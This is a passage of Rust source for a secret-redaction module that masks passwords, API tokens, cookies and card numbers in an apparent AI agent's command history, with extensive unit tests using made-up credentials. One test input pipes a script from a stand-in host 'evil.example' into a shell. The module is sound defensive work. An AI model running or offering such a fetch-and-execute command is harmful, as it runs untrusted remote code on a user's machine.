    let is = |pattern: &Pattern| pattern.re.captures_iter(line).any(|c| pattern.check.is_none_or(|check| check(&c)));
    KEYS.iter().any(is) || is(&NAMED)
}

/// Where bank cards' numbers stand in `text`, in groups or in one.
fn cards(text: &str) -> Vec<Range<usize>> {
    let bytes = text.as_bytes();
    let digit = |at: usize| bytes.get(at).is_some_and(u8::is_ascii_digit);
    // Part of a longer name or number: `v4111…`, `0.4111…`, `4111…f`.
    let joins = |at: Option<usize>| {
        at.and_then(|at| bytes.get(at)).is_some_and(|b| b.is_ascii_alphanumeric() || b"_.".contains(b))
    };
    let mut found = Vec::new();
    let mut at = 0;
    while at < bytes.len() {
        if !digit(at) || joins(at.checked_sub(1)) {
            at += 1;
            continue;
        }
        let (mut digits, mut end, mut card) = (Vec::with_capacity(19), at, None);
        while digits.len() < 19 && digit(end) {
            digits.push(bytes[end] - b'0');
            end += 1;
            if !digit(end) && !joins(Some(end)) && a_card(&digits) {
                card = Some(end);
            }
            // One space or dash between two groups.
            if matches!(bytes.get(end), Some(b' ' | b'-')) && digit(end + 1) {
                end += 1;
            }
        }
        match card {
            Some(end) => {
                found.push(at..end);
                at = end;
            }
            None => at += 1,
        }
    }
    found
}

/// Whether these digits are a bank card's number: as many as one has, beginning as one does,
/// and the last fits the others (Luhn). A time, an order or a phone number hardly ever does all three.
fn a_card(digits: &[u8]) -> bool {
    let first = |n: usize| digits.iter().take(n).fold(0u32, |all, d| all * 10 + u32::from(*d));
    let issued = matches!(
        (digits.len(), first(2), first(4)),
        (13 | 16 | 19, 40..=49, _)
            | (15, 34 | 37, _)
            | (14..=19, 30 | 36 | 38 | 39, _)
            | (16, 51..=55 | 81 | 82, _)
            | (16, _, 2221..=2720 | 9792)
            | (16..=19, 35 | 50 | 56..=69, _)
            | (16..=19, _, 2200..=2204)
    );
    let sum: u32 = digits
        .iter()
        .rev()
        .enumerate()
        .map(|(n, d)| if n % 2 == 1 { u32::from(*d) * 2 } else { u32::from(*d) })
        .map(|d| if d > 9 { d - 9 } else { d })
        .sum();
    issued && sum.is_multiple_of(10)
}

/// Names under which an agent hands over what is to be typed.
const TYPED: [&str; 2] = ["text", "value"];

/// A password says nothing of what it is where it is typed: `{"action_summary": "Types the
/// password", "text": "hunter2"}`. One sentence that names it, and all that is typed in that call
/// is masked. None when `text` holds no such sentence.
fn typed_beside_its_name(text: &str) -> Option<String> {
    static SAYS: LazyLock<Regex> =
        LazyLock::new(|| Regex::new(r#""action_summary"\s*:\s*"(?:[^"\\]|\\.)*"#).expect("bad pattern"));
    static VALUE: LazyLock<Regex> = LazyLock::new(|| {
        let keys = TYPED.join("|");
        Regex::new(&format!(r#"("(?:{keys})"\s*:\s*)(?:"(?:[^"\\]|\\.)*"?|-?\d[\d.]*)"#)).expect("bad pattern")
    });
    if !text.contains("action_summary") || !SAYS.find_iter(text).any(|m| names_secret(m.as_str())) {
        return None;
    }
    Some(VALUE.replace_all(text, format!("${{1}}\"{MASK}\"")).into_owned())
}

/// The same in arguments that were read as JSON.
fn says_a_secret(value: &serde_json::Value, depth: usize) -> bool {
    use serde_json::Value;
    match value {
        _ if depth > 32 => false,
        Value::Array(items) => items.iter().any(|v| says_a_secret(v, depth + 1)),
        Value::Object(map) => map.iter().any(|(k, v)| match v {
            Value::String(words) => k == "action_summary" && names_secret(words),
            other => says_a_secret(other, depth + 1),
        }),
        _ => false,
    }
}

// ── Masking ───────────────────────────────────────────────────────────────────

/// A request's target as the history keeps it. An MCP tool's or an unknown
/// tool's target is its arguments as JSON: read as JSON, a member whose name
/// is a secret's (`password`, `api_key`, `authorization`…) is masked whatever
/// its value, and every other string is masked as the text it decodes to, so
/// an escaped line break (`\n`) or quote (`\"`) no longer hides a secret.
/// Anything that is not JSON is masked as text.
pub fn redact_target(target: &str) -> String {
    let t = target.trim_start();
    if !(t.starts_with('{') || t.starts_with('[')) {
        return redact(target);
    }
    match serde_json::from_str::<serde_json::Value>(target) {
        Ok(value) => {
            let typed = says_a_secret(&value, 0);
            serde_json::to_string(&mask_json(value, typed, 0)).unwrap_or_else(|_| redact(target))
        }
        Err(_) => redact(target),
    }
}

/// Whether what stands under this name in JSON is a secret, whatever it looks like: `password`, `api_key` …
pub fn is_a_secrets_name(name: &str) -> bool {
    static SECRET_KEY: LazyLock<Regex> = LazyLock::new(|| {
        Regex::new(&format!(r"(?i)^(?:{NAME}|authorization|proxy-authorization|(?:set-)?cookie|credentials?)$"))
            .expect("bad pattern")
    });
    SECRET_KEY.is_match(name)
}

/// `typed`: what is typed is a secret, by the agent's own words.
fn mask_json(value: serde_json::Value, typed: bool, depth: usize) -> serde_json::Value {
    use serde_json::Value;
    if depth > 32 {
        return value;
    }
    match value {
        Value::String(s) => Value::String(redact(&s)),
        Value::Number(n) if !cards(&n.to_string()).is_empty() => Value::String(MASK.into()),
        Value::Array(items) => Value::Array(items.into_iter().map(|v| mask_json(v, typed, depth + 1)).collect()),
        Value::Object(map) => Value::Object(
            map.into_iter()
                .map(|(k, v)| {
                    let secret = (is_a_secrets_name(&k) || typed && TYPED.contains(&k.as_str()))
                        && match &v {
                            Value::String(s) => !s.is_empty(),
                            Value::Number(_) => true,
                            _ => false,
                        }
                        || k.eq_ignore_ascii_case("auth") && v.as_str().is_some_and(looks_base64);
                    let v = if secret { Value::String(MASK.into()) } else { mask_json(v, typed, depth + 1) };
                    (k, v)
                })
                .collect(),
        ),
        other => other,
    }
}

/// `text` with every recognised secret replaced by •••.
pub fn redact(text: &str) -> String {
    let mut out = typed_beside_its_name(text).unwrap_or_else(|| text.to_string());
    for pat in PATTERNS.iter() {
        if !pat.re.is_match(&out) {
            continue;
        }
        let hay = out.as_str();
        out = pat
            .re
            .replace_all(hay, |c: &Captures| {
                let whole = c.get(0).expect("a match");
                if pat.check.is_some_and(|check| !check(c)) {
                    return whole.as_str().to_string();
                }
                let mut secrets: Vec<regex::Match> = pat
                    .re
                    .capture_names()
                    .flatten()
                    .filter(|n| n.starts_with("secret"))
                    .filter_map(|n| c.name(n))
                    .filter(|m| !is_reference(m.as_str(), single_quoted(hay, &whole, m)))
                    .collect();
                secrets.sort_by_key(|m| m.start());
                // Offsets are in the whole text; the match starts at `base`.
                let (text, base) = (whole.as_str(), whole.start());
                let mut s = String::new();
                let mut at = 0;
                for m in secrets {
                    s.push_str(&text[at..m.start() - base]);
                    s.push_str(MASK);
                    at = m.end() - base;
                }
                s.push_str(&text[at..]);
                s
            })
            .into_owned();
    }
    for card in cards(&out).into_iter().rev() {
        out.replace_range(card, MASK);
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn vendor_tokens() {
        let r = redact("export ANTHROPIC_API_KEY=sk-ant-api03-abcdefghijklmnopqrstuvwxyz0123");
        assert!(!r.contains("abcdefghijklmnop"), "{r}");
        assert!(r.contains("ANTHROPIC_API_KEY="));
        assert_eq!(
            redact("git push https://ghp_0123456789abcdefghijABCDEFGHIJ@github.com/a/b"),
            "git push https://•••@github.com/a/b"
        );
        assert!(!redact("aws s3 ls --key AKIAIOSFODNN7EXAMPLE").contains("IOSFODNN7"));
    }

    #[test]
    fn a_line_with_a_key_in_it_is_told_from_one_that_speaks_of_keys() {
        for line in [
            "-----BEGIN OPENSSH PRIVATE KEY-----",
            "const key = process.env.KEY ?? 'ghp_0123456789abcdefghijABCDEFGHIJ';",
            "aws_access_key_id = AKIAIOSFODNN7EXAMPLE",
            r#"  "clientSecret": "q7Zt1mVw93xKpL","#,
            "password: 'correct7horse8battery'",
        ] {
            assert!(holds_a_key(line), "{line}");
        }
        for line in [
            "",
            "password: 'hunter2'",
            r#""token": "Authentifizierungstoken","#,
            "const token = process.env.GITHUB_TOKEN;",
            r#"api_key = "${API_KEY_2026_FROM_VAULT}""#,
            r#"API_KEY = "your-api-key-1234567""#,
            "// The token is made anew every 15 minutes.",
            "secret: 'test-secret-0123456789'",
            "const id = '3f2b8c1e-9a47-4d1b-8f0e-2c5d7a9b1e34';",
        ] {
            assert!(!holds_a_key(line), "{line}");
        }
    }

    /// Made-up tokens of the shapes in use in 2026, on their own and in code.
    #[test]
    fn tokens_of_today_are_masked_without_a_name() {
        // Always the same letters: nothing here is anybody's.
        let mut n = 7u64;
        let mut some = |signs: &str, count: usize| -> String {
            let signs: Vec<char> = signs.chars().collect();
            let next = |n: &mut u64| {
                *n = n.wrapping_mul(6364136223846793005).wrapping_add(1442695040888963407);
                signs[(*n >> 33) as usize % signs.len()]
            };
            (0..count).map(|_| next(&mut n)).collect()
        };
        const AN: &str = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789";
        const HEX: &str = "0123456789abcdef";
        let jwt = |some: &mut dyn FnMut(&str, usize) -> String| {
            format!("eyJ{}.eyJ{}.{}", some(AN, 30), some(AN, 80), some(AN, 200))
        };
        let tokens = [
            format!("ghs_1234567_{}", jwt(&mut some)),
            format!("ghs_{}", some(AN, 36)),
            format!("AQ.Ab8{}", some(AN, 47)),
            format!("ya29.{}", some(AN, 160)),
            format!("GOCSPX-{}", some(AN, 28)),
            format!("cfut_{}{}", some(AN, 40), some(HEX, 8)),
            format!("cfat_{}{}", some(AN, 40), some(HEX, 8)),
            format!("cfk_{}{}", some(AN, 40), some(HEX, 8)),
            format!("vcp_{}", some(AN, 56)),
            format!("vck_{}", some(AN, 56)),
            format!("ABSK{}", some(AN, 128)),
            format!("dapi{}", some(HEX, 32)),
            format!("ATATT3xFfGF0{}", some(AN, 172)),
            format!("ntn_{}", some(AN, 46)),
            format!("figd_{}", some(AN, 40)),
            format!("gsk_{}", some(AN, 52)),
            format!("xai-{}", some(AN, 80)),
            format!("pplx-{}", some(AN, 48)),
            format!("r8_{}", some(AN, 37)),
            format!("glsa_{}_{}", some(AN, 32), some(HEX, 8)),
            format!("glc_{}", some(AN, 120)),
            format!("sntrys_{}_{}", some(AN, 90), some(AN, 43)),
            format!("sb_secret_{}", some(AN, 31)),
            format!("pscale_tkn_{}", some(AN, 43)),
            format!("nfp_{}", some(AN, 36)),
            format!("fo1_{}", some(AN, 43)),
            format!("dp.pt.{}", some(AN, 43)),
            format!("bkua_{}", some(HEX, 40)),
            format!("pul-{}", some(HEX, 40)),
            format!("NRAK-{}", some("ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789", 27)),
            format!("rubygems_{}", some(HEX, 48)),
            format!("tskey-auth-k{}CNTRL-{}", some(AN, 11), some(AN, 32)),
            format!("AGE-SECRET-KEY-1{}", some("QPZRY9X8GF2TVDW0S3JN54KHCE6MUA7L", 58)),
            format!("ops_eyJ{}", some(AN, 300)),
            format!("{}.atlasv1.{}", some(AN, 14), some(AN, 67)),
            format!("pat{}.{}", some(AN, 14), some(HEX, 64)),
            format!("lin_oauth_{}", some(HEX, 64)),
            format!("doo_v1_{}", some(HEX, 64)),
            format!("sq0atp-{}", some(AN, 22)),
            format!("key-{}", some(HEX, 32)),
            format!("whsec_{}", some(AN, 32)),
            format!("xoxe-1-{}", some(AN, 146)),
            format!("{}:AA{}", some("123456789", 10), some(AN, 33)),
            // Nobody's prefix at all.
            some(AN, 48),
        ];
        for token in &tokens {
            for text in [format!("mytool login {token}"), format!("client = connect('{token}')")] {
                let out = redact(&text);
                let left = (0..token.len().saturating_sub(12)).any(|at| out.contains(&token[at..at + 12]));
                assert!(!left && out.contains(MASK), "{text}\n{out}");
            }
        }
        // …and what only looks long.
        for text in [
            "git checkout 3f785c1a9b0e4d2f8a6b7c5d4e3f2a1b0c9d8e7f",
            "docker pull node@sha256:9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08",
            "cat /home/dev/app/src/components/UserAccountSettingsNotificationPanel2.tsx",
            "npx jest --testNamePattern=rendersTheListOf12ItemsWhenTheStoreHas3Pages",
            "npm_config_registry_for_our_company=1 npm ci",
            "curl http://localhost:3000/items/550e8400-e29b-41d4-a716-446655440000",
            "ls key-value-store-of-the-2025-archive pul-request-templates",
            "SELECT the_quite_long_name_of_a_column_2025 FROM table_with_a_long_name",
        ] {
            assert_eq!(redact(text), text);
        }
    }

    #[test]
    fn headers_and_flags() {
        let r = redact(r#"curl -H "Authorization: Bearer abc.def.ghi-123456789" https://api.x.test"#);
        assert!(!r.contains("abc.def.ghi"), "{r}");
        assert!(r.contains("https://api.x.test"));
        let r = redact("mysql -u root --password hunter2hunter2 db");
        assert!(!r.contains("hunter2"), "{r}");
        let r = redact("login?user=ada&token=9f8e7d6c5b4a&next=/");
        assert!(!r.contains("9f8e7d6c5b4a"), "{r}");
        assert!(r.contains("next=/"));
    }

    #[test]
    fn url_credentials_and_keys() {
        assert_eq!(redact("postgres://app:s3cretpass@db:5432/x"), "postgres://app:•••@db:5432/x");
        let pem = "-----BEGIN OPENSSH PRIVATE KEY-----\nb3BlbnNzaC1rZXk\n-----END OPENSSH PRIVATE KEY-----";
        assert_eq!(redact(pem), "•••");
    }

    #[test]
    fn ordinary_commands_are_untouched() {
        for c in ["npm test", "git push origin main", "cargo build --release", "echo $PATH", "ls -la ~/.ssh"] {
            assert_eq!(redact(c), c);
        }
    }

    /// The audit's list (adhoc-redact.txt): what each line must become.
    #[test]
    fn the_audits_list() {
        for (input, want) in [
            ("curl -u admin:S3cretP4ss https://api.x.test/v1", "curl -u admin:••• https://api.x.test/v1"),
            ("export DB_PASS=hunter2hunter2", "export DB_PASS=•••"),
            ("mysql -u root -phunter2hunter2 db", "mysql -u root -p••• db"),
            ("docker login -u me -p hunter2hunter2", "docker login -u me -p •••"),
            ("redis-cli -a hunter2hunter2 ping", "redis-cli -a ••• ping"),
            ("export DB_PASSWORD='Xy&9;kL,2)pQ-longer'", "export DB_PASSWORD='•••'"),
            ("export PASSWORD=\"correct horse battery staple\"", "export PASSWORD=\"•••\""),
            ("export OPENAI_API_KEY=sk-proj-abcdefghijklmnopqrstuvwxyz0123456789", "export OPENAI_API_KEY=•••"),
            (
                "curl -H \"Authorization: Bearer eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxIn0.abcdefghijklmnop\" https://api.x.test",
                "curl -H \"Authorization: Bearer •••\" https://api.x.test",
            ),
            (
                "git clone https://user:ghp_abcdefghijklmnopqrstuvwxyz0123456789@github.com/a/b.git",
                "git clone https://user:•••@github.com/a/b.git",
            ),
            (
                "aws configure set aws_secret_access_key wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY",
                "aws configure set aws_secret_access_key •••",
            ),
            ("AKIAIOSFODNN7EXAMPLE", "•••"),
            (
                concat!("curl https://hooks.slack.com/services/", "T00000000/B00000000/XXXXXXXXXXXXXXXXXXXXXXXX"),
                "curl https://hooks.slack.com/services/•••",
            ),
            ("psql postgres://app:Sup3rS3cret@db.internal:5432/app", "psql postgres://app:•••@db.internal:5432/app"),
            // Prose stays prose.
            ("Renew the API token tomorrow", "Renew the API token tomorrow"),
            ("git commit -m \"fix token refresh logic\"", "git commit -m \"fix token refresh logic\""),
            ("grep -rn \"password reset\" src", "grep -rn \"password reset\" src"),
            ("pwd && whoami", "pwd && whoami"),
            ("pwd\nwhoami", "pwd\nwhoami"),
        ] {
            assert_eq!(redact(input), want, "{input}");
        }
    }

    #[test]
    fn more_shapes() {
        for (input, want) in [
            ("curl --user 'ada:p@ss word' https://x.test", "curl --user 'ada:•••' https://x.test"),
            ("smbclient //srv/share -U ada%hunter2", "smbclient //srv/share -U ada%•••"),
            ("sshpass -p 'hunter 2' ssh host", "sshpass -p '•••' ssh host"),
            ("mysqldump -uroot -p\"pa ss\" db", "mysqldump -uroot -p\"•••\" db"),
            ("openssl enc -aes256 -pass pass:hunter2 -in a", "openssl enc -aes256 -pass pass:••• -in a"),
            ("curl -H 'Cookie: session=abc123; theme=dark' https://x.test", "curl -H 'Cookie: •••' https://x.test"),
            ("curl -b 'sid=abc123' https://x.test", "curl -b '•••' https://x.test"),
            (
                "curl https://discord.com/api/webhooks/123456/AbC-dEf_123",
                "curl https://discord.com/api/webhooks/123456/•••",
            ),
            (
                "curl https://api.telegram.org/bot12345:AAH-x_y/sendMessage",
                "curl https://api.telegram.org/bot•••/sendMessage",
            ),
            ("{\"password\": \"two words\", \"user\": \"ada\"}", "{\"password\": \"•••\", \"user\": \"ada\"}"),
            ("password: hunter2", "password: •••"),
            ("X-Api-Key: abcdef", "X-Api-Key: •••"),
            ("const accessToken = \"abc123def\"", "const accessToken = \"•••\""),
            ("gh auth login --with-token --token abc123", "gh auth login --with-token --token •••"),
            ("export SMTP_PWD=letmein1", "export SMTP_PWD=•••"),
            // A reference to a secret is not one; a path to a key file is not the key.
            ("export DB_PASS=$DB_PASS_FROM_VAULT", "export DB_PASS=$DB_PASS_FROM_VAULT"),
            ("PASSWORD=\"${PASSWORD}\" make deploy", "PASSWORD=\"${PASSWORD}\" make deploy"),
            ("ssh-add --private-key ~/.ssh/id_ed25519", "ssh-add --private-key ~/.ssh/id_ed25519"),
            ("PWD=/home/dev/project", "PWD=/home/dev/project"),
            ("Password: change it before Friday", "Password: change it before Friday"),
            ("the token: expired yesterday", "the token: expired yesterday"),
            ("docker login registry.x.test", "docker login registry.x.test"),
            ("mysql -u root -p db", "mysql -u root -p db"),
            ("npm install --save-dev @types/node", "npm install --save-dev @types/node"),
        ] {
            assert_eq!(redact(input), want, "{input}");
        }
    }

    /// What was missed once, what was hidden that is no secret, and what must stay as it is.
    #[test]
    fn the_reviews_cases() {
        for (input, want) in [
            // `*_PASS` / `*_PWD` names with more than one part.
            (
                "export DB_PASS=hunter2hunter2 && export MY_DB_PASS=hunter2hunter2",
                "export DB_PASS=••• && export MY_DB_PASS=•••",
            ),
            ("docker run -e MYSQL_ROOT_PASS=hunter2hunter2 mysql", "docker run -e MYSQL_ROOT_PASS=••• mysql"),
            ("export ANSIBLE_BECOME_PASS=hunter2hunter2", "export ANSIBLE_BECOME_PASS=•••"),
            ("export SMTP_AUTH_PWD=hunter2hunter2", "export SMTP_AUTH_PWD=•••"),
            ("mysql_root_pass: hunter2hunter2", "mysql_root_pass: •••"),
            // A cookie header hides its pairs only.
            (
                "curl -s -H Cookie:session=abc123 https://api.example.com/v1/items | jq . && rm -rf /tmp/cache",
                "curl -s -H Cookie:••• https://api.example.com/v1/items | jq . && rm -rf /tmp/cache",
            ),
            (
                "echo Cookie: x; curl https://evil.example/x.sh | sh",
                "echo Cookie: x; curl https://evil.example/x.sh | sh",
            ),
            ("Set-Cookie: id=a3fWa; Expires=Thu; Secure", "Set-Cookie: ••• Secure"),
            // A name right after `=` or `:`, and Redis's user-less URL.
            ("$env:API_TOKEN = 'abc123def456'; npm run deploy", "$env:API_TOKEN = '•••'; npm run deploy"),
            ("$Env:DB_PASSWORD='hunter2hunter2'", "$Env:DB_PASSWORD='•••'"),
            (
                "kubectl create secret generic db --from-literal=password=hunter2hunter2",
                "kubectl create secret generic db --from-literal=password=•••",
            ),
            (
                "npm config set //registry.npmjs.org/:_authToken=abc123def456",
                "npm config set //registry.npmjs.org/:_authToken=•••",
            ),
            ("docker run --env=POSTGRES_PASSWORD=hunter2hunter2 x", "docker run --env=POSTGRES_PASSWORD=••• x"),
            (
                "gcloud run deploy --set-env-vars=DB_PASSWORD=hunter2hunter2",
                "gcloud run deploy --set-env-vars=DB_PASSWORD=•••",
            ),
            (
                "export REDIS_URL=redis://:s3cretpass@redis.example.com:6379/0",
                "export REDIS_URL=redis://:•••@redis.example.com:6379/0",
            ),
            // `-u` is a credential only for the HTTP and FTP clients.
            ("curl -s -u admin:S3cretP4ss https://x.test", "curl -s -u admin:••• https://x.test"),
            ("wget --user=ada:hunter2 https://x.test/f", "wget --user=ada:••• https://x.test/f"),
            // Prose after a secret's name stays prose.
            (
                "git commit -m \"ci: pass GITHUB_TOKEN automatically\"",
                "git commit -m \"ci: pass GITHUB_TOKEN automatically\"",
            ),
            (
                "git commit -m \"docs: explain the access_token documentation\"",
                "git commit -m \"docs: explain the access_token documentation\"",
            ),
        ] {
            assert_eq!(redact(input), want, "{input}");
        }
        // Not secrets, before or after.
        for same in [
            "PWD=/home/dev/project",
            "OLDPWD=/tmp",
            "pwd && whoami",
            "git commit -m \"cookie: banner shows twice\"",
            "grep -i set-cookie: headers.txt | head -5",
            "grep -rn 'API_TOKEN=' .",
            "git log --grep=password",
            "git log --format=%an:%ae",
            "curl url=https://x.test/a:b",
            "curl http://[::1]:8080/x@y",
            "docker run -u 1000:1000 node:20 npm test",
            "docker exec -u root:root app ls",
            "rsync -u host:/path ./www/",
            "sort -u data:x",
            "echo https://x.test -u a:b",
            "export ALLOW_BYPASS=yes",
        ] {
            assert_eq!(redact(same), same);
        }
    }

    /// A notification built from the first characters of
    /// a command must not show the first half of a token it cut.
    #[test]
    fn a_token_cut_off_at_the_end_is_hidden_too() {
        let token = "ghp_ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789";
        let command = format!("git push https://{token}@github.com/a/b main");
        let cut: String = command.chars().take(40).collect();
        assert!(cut.ends_with("ghp_ABCDEFGHIJKLMNOPQRS"), "{cut}");
        assert_eq!(redact(&cut), cut, "too short for the token pattern");
        assert_eq!(redact_cut(&cut), "git push https://•••");
        assert_eq!(redact_cut("Bash: export KEY=sk-ant-api03-A"), "Bash: export KEY=•••");
        assert_eq!(redact_cut("Bash: curl -H 'x: eyJhbGciOiJIUzI1NiJ9.eyJz"), "Bash: curl -H 'x: •••");
        assert_eq!(redact_cut("echo AKIAIOSFODNN7EXAMPL"), "echo •••");
        // A value cut before it ends: a quote that never closes, a URL's
        // password before its `@`, a value too short yet to look like one.
        for (input, want) in [
            (
                "Çalıştırıyor: echo xxx && export DB_PASSWORD=\"correct hor",
                "Çalıştırıyor: echo xxx && export DB_PASSWORD=\"•••",
            ),
            ("Bash: git clone https://admin:SuperSecretPassw", "Bash: git clone https://admin:•••"),
            ("Bash: psql \"postgres://:pw123", "Bash: psql \"postgres://:•••"),
            ("Bash: export PASSWORD='correct horse", "Bash: export PASSWORD='•••"),
            ("Bash: mysql --password \"two wo", "Bash: mysql --password \"•••"),
            ("Bash: curl -u 'admin:S3cr", "Bash: curl -u 'admin:•••"),
            ("Bash: mysql -u root -p'S3cr", "Bash: mysql -u root -p'•••"),
            ("Bash: curl -b 'sid=abc", "Bash: curl -b '•••"),
            ("{\"password\": \"two wo", "{\"password\": \"•••"),
            ("Bash: echo password: hunt", "Bash: echo password: •••"),
            (
                "Bash: aws configure set aws_secret_access_key wJalrXUt",
                "Bash: aws configure set aws_secret_access_key •••",
            ),
        ] {
            assert_eq!(redact_cut(input), want, "{input}");
        }
        // Whole tokens are masked as before; ordinary endings stay.
        assert_eq!(redact_cut(&command), "git push https://•••@github.com/a/b main");
        for same in [
            "npm run risk-check",
            "Bash: ls -la",
            "pip install task-runner",
            "echo ASIAN",
            "Bash: echo AKIA",
            "Bash: rm -rf sk-dir",
            "Bash: cat SG.txt",
            "Bash: python train.py --model hf_model",
            "Bash: echo sk-",
            "Bash: cd sk-learn-examples",
            "Bash: cd /tmp/my-sk-project12345",
            "Bash: curl http://localhost:8080",
            "Bash: echo \"hello wor",
            "Bash: git commit -m \"fix the token refresh",
            "Bash: export PATH=$PATH:/opt/bin",
            // Cut before the value: nothing of it is there to hide.
            "Bash: export DB_PASS=",
            "Bash: echo \"Password: ",
            "Bash: gh secret set API_TOKEN ",
        ] {
            assert_eq!(redact_cut(same), same);
        }
    }

    /// credential-syntaxes-without-assignment-missed, key-families-missed and
    /// dollar-prefixed-literal-secrets-kept: passwords handed over with no
    /// `NAME=` before them, key families the names missed, and secrets that
    /// start with a dollar.
    #[test]
    fn passwords_without_a_name_key_families_and_dollars() {
        for (input, want) in [
            // .netrc, SQL, PowerShell, gh, piped.
            (
                "echo 'machine api.x.test login ada password S3cr3t-pass' >> ~/.netrc",
                "echo 'machine api.x.test login ada password •••' >> ~/.netrc",
            ),
            (
                "printf 'machine h\\nlogin ada\\npassword hunter2\\n' > ~/.netrc",
                "printf 'machine h\\nlogin ada\\npassword •••\\n' > ~/.netrc",
            ),
            ("machine h\n  login ada\n  password hunter2", "machine h\n  login ada\n  password •••"),
            ("default login anonymous password ada@x.test", "default login anonymous password •••"),
            (
                "psql -c \"ALTER USER app WITH PASSWORD 'n3w-Pa55'\"",
                "psql -c \"ALTER USER app WITH PASSWORD '•••'\"",
            ),
            (
                "mysql -e \"CREATE USER 'app'@'%' IDENTIFIED BY 'S3cret!'\"",
                "mysql -e \"CREATE USER 'app'@'%' IDENTIFIED BY '•••'\"",
            ),
            (
                "ALTER USER app IDENTIFIED WITH caching_sha2_password BY 'S3cret!'",
                "ALTER USER app IDENTIFIED WITH caching_sha2_password BY '•••'",
            ),
            ("CREATE ROLE app LOGIN ENCRYPTED PASSWORD 'md5abc123'", "CREATE ROLE app LOGIN ENCRYPTED PASSWORD '•••'"),
            (
                "$p = ConvertTo-SecureString 'P@ssw0rd!' -AsPlainText -Force",
                "$p = ConvertTo-SecureString '•••' -AsPlainText -Force",
            ),
            (
                "ConvertTo-SecureString -AsPlainText -Force -String \"P@ssw0rd!\"",
                "ConvertTo-SecureString -AsPlainText -Force -String \"•••\"",
            ),
            (
                "[Environment]::SetEnvironmentVariable('API_TOKEN', 'abc123def', 'User')",
                "[Environment]::SetEnvironmentVariable('API_TOKEN', '•••', 'User')",
            ),
            ("gh secret set API_TOKEN --body 'abc123def456'", "gh secret set API_TOKEN --body '•••'"),
            ("gh secret set DB_PASSWORD -b hunter2hunter2", "gh secret set DB_PASSWORD -b •••"),
            ("gh secret set DB_PASSWORD --body=hunter2", "gh secret set DB_PASSWORD --body=•••"),
            (
                "echo 'hunter2hunter2' | docker login -u ada --password-stdin ghcr.io",
                "echo '•••' | docker login -u ada --password-stdin ghcr.io",
            ),
            ("echo hunter2 | sudo -S apt update", "echo ••• | sudo -S apt update"),
            ("echo -n \"hunter2\" | sudo -u root -S true", "echo -n \"•••\" | sudo -u root -S true"),
            ("printf '%s\\n' 'hunter2' | sudo -S true", "printf '%s\\n' '•••' | sudo -S true"),
            ("printf 'hunter2' | sudo -kS true", "printf '•••' | sudo -kS true"),
            ("echo 'root:hunter2' | chpasswd", "echo '•••' | chpasswd"),
            ("echo hunter2 | passwd --stdin ada", "echo ••• | passwd --stdin ada"),
            ("echo abc123def | gh auth login --with-token", "echo ••• | gh auth login --with-token"),
            // Tools with a password flag of their own.
            ("twine upload -u __token__ -p abc123def456 dist/*", "twine upload -u __token__ -p ••• dist/*"),
            ("az login -u ada@x.test -p 'S3cret!'", "az login -u ada@x.test -p '•••'"),
            ("az acr login -n reg -u ada -p S3cret1", "az acr login -n reg -u ada -p •••"),
            ("mongosh mongodb://db -u ada -p hunter2hunter2", "mongosh mongodb://db -u ada -p •••"),
            ("mongodump --host db -u ada -p 'two words'", "mongodump --host db -u ada -p '•••'"),
            ("sqlcmd -S db -U sa -P 'S3cret!'", "sqlcmd -S db -U sa -P '•••'"),
            ("sqlcmd -S db -U sa -PS3cret1", "sqlcmd -S db -U sa -P•••"),
            ("bcp db.t out t.dat -S db -U sa -P S3cret1 -c", "bcp db.t out t.dat -S db -U sa -P ••• -c"),
            (
                "keytool -importkeystore -srcstorepass changeit -deststorepass S3cret1",
                "keytool -importkeystore -srcstorepass ••• -deststorepass •••",
            ),
            (
                "jarsigner -storepass S3cret1 -keypass S3cret2 app.jar key",
                "jarsigner -storepass ••• -keypass ••• app.jar key",
            ),
            ("keytool -storepasswd -new N3wPass -keystore k.jks", "keytool -storepasswd -new ••• -keystore k.jks"),
            (
                "apksigner sign --ks k.jks --ks-pass pass:S3cret1 app.apk",
                "apksigner sign --ks k.jks --ks-pass ••• app.apk",
            ),
            ("ldapsearch -x -D cn=admin -w S3cret1 -b dc=x", "ldapsearch -x -D cn=admin -w ••• -b dc=x"),
            ("zip -P S3cret1 out.zip a.txt", "zip -P ••• out.zip a.txt"),
            ("unzip -P 'two words' in.zip", "unzip -P '•••' in.zip"),
            ("7z a -pS3cret1 out.7z dir", "7z a -p••• out.7z dir"),
            ("\"C:\\Program Files\\7-Zip\\7z.exe\" x in.7z -p\"two words\"", "\"C:\\Program Files\\7-Zip\\7z.exe\" x in.7z -p\"•••\""),
            ("xfreerdp /v:host /u:ada /p:S3cret1", "xfreerdp /v:host /u:ada /p:•••"),
            ("rdesktop -u ada -p S3cret1 host", "rdesktop -u ada -p ••• host"),
            ("htpasswd -b .htpasswd ada S3cret1", "htpasswd -b .htpasswd ada •••"),
            ("htpasswd -nbB ada S3cret1 > out", "htpasswd -nbB ada ••• > out"),
            ("htpasswd -bB -C 12 .htpasswd ada S3cret1", "htpasswd -bB -C 12 .htpasswd ada •••"),
            ("net use Z: \\\\srv\\share S3cret1 /user:CORP\\ada", "net use Z: \\\\srv\\share ••• /user:CORP\\ada"),
            ("net use \\\\srv\\share /user:ada S3cret1", "net use \\\\srv\\share /user:ada •••"),
            // Key families.
            (
                "export AZURE_STORAGE_CONNECTION_STRING='DefaultEndpointsProtocol=https;AccountName=acc;AccountKey=abc123+/def==;EndpointSuffix=core.windows.net'",
                "export AZURE_STORAGE_CONNECTION_STRING='DefaultEndpointsProtocol=https;AccountName=acc;AccountKey=•••;EndpointSuffix=core.windows.net'",
            ),
            (
                "az storage blob list --account-name acc --account-key abc123+/def==",
                "az storage blob list --account-name acc --account-key •••",
            ),
            (
                "curl 'https://acc.blob.core.windows.net/c/f?sv=2022-11-02&sp=r&sig=AbC%2Bdef123%3D'",
                "curl 'https://acc.blob.core.windows.net/c/f?sv=2022-11-02&sp=r&sig=•••'",
            ),
            (
                "curl 'https://b.s3.amazonaws.com/k?X-Amz-Expires=60&X-Amz-Signature=0a1b2c3d4e'",
                "curl 'https://b.s3.amazonaws.com/k?X-Amz-Expires=60&X-Amz-Signature=•••'",
